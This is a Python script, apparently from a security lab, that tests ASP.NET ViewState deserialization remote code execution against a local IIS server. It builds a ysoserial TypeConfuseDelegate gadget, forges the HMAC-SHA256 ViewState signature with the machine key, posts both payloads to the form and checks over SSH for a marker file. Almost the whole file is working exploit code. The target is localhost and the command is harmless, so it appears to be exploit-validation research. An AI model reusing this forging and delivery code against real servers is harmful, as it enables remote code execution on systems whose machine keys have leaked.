"""Strict A/B: same command, wrapper+Python-sign vs ysoserial-real, same POST."""
import base64, hashlib, hmac, json, os, struct, subprocess, sys, time
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import iis2bleed_universal as core
import iis2bleed_rce as rce

# Lab machineKey and VM password are not committed; export them to run this.
REAL = os.environ.get("LAB_VALIDATION_KEY", "")
LAB_PASSWORD = os.environ.get("LAB_PASSWORD", "")
HOST, PORT, TLS, PATH = "127.0.0.1", 18443, True, "/iis2bleed/app.aspx"
YS = r"C:\lab\ysoserial\Release\ysoserial.exe"
CMD = r"cmd /c echo AB-123 > C:\Windows\Temp\ab123.txt"
MARK = r"C:\Windows\Temp\ab123.txt"

def ssh(cmd, stdin=None):
    return subprocess.run(
        ["sshpass", "-p", LAB_PASSWORD, "ssh", "-o", "StrictHostKeyChecking=no",
         "-o", "UserKnownHostsFile=/dev/null", "-p", "2222", "windows@127.0.0.1", cmd],
        capture_output=True, text=True, input=stdin).stdout.strip()

def marker():
    return ssh(f"if (Test-Path '{MARK}') {{ Get-Content '{MARK}' }} else {{ 'MISSING' }}")

def post(viewstate, label):
    ssh(f"Remove-Item '{MARK}' -ErrorAction SilentlyContinue")
    html = core.fetch_page(HOST, PORT, TLS, PATH, insecure=True)
    hidden, submits, others, generator = rce.parse_form(html)
    fields = dict(hidden)
    fields["__VIEWSTATE"] = viewstate
    fields["__VIEWSTATEGENERATOR"] = generator
    fields.update(submits)
    fields.update(others)
    status, _ = rce.post_form(HOST, PORT, TLS, PATH, fields, insecure=True)
    time.sleep(1.5)
    print(f"[{label}] status={status} marker={marker()!r}")

def main():
    real = ssh(f'{YS} -p ViewState -g TypeConfuseDelegate -c "{CMD}" '
               f'--generator=8DC67581 --validationalg=HMACSHA256 '
               f'--validationkey={REAL} --showraw')
    up_b64 = ssh("powershell -NoProfile -ExecutionPolicy Bypass -File C:/lab/ysoserial-gen.ps1",
                 stdin=json.dumps({"gadget": "TypeConfuseDelegate", "command": CMD,
                                   "generator": "8DC67581",
                                   "validationalg": "HMACSHA256"}))
    up = base64.b64decode(up_b64)
    key = bytes.fromhex(REAL)
    mac = hmac.new(key, up + struct.pack("<I", 0x8DC67581), hashlib.sha256).digest()
    ours = base64.b64encode(up + mac).decode()
    print("payloads equal:", real.strip() == ours)
    post(real.strip(), "ysoserial-real")
    post(ours, "wrapper+python-sign")

main()
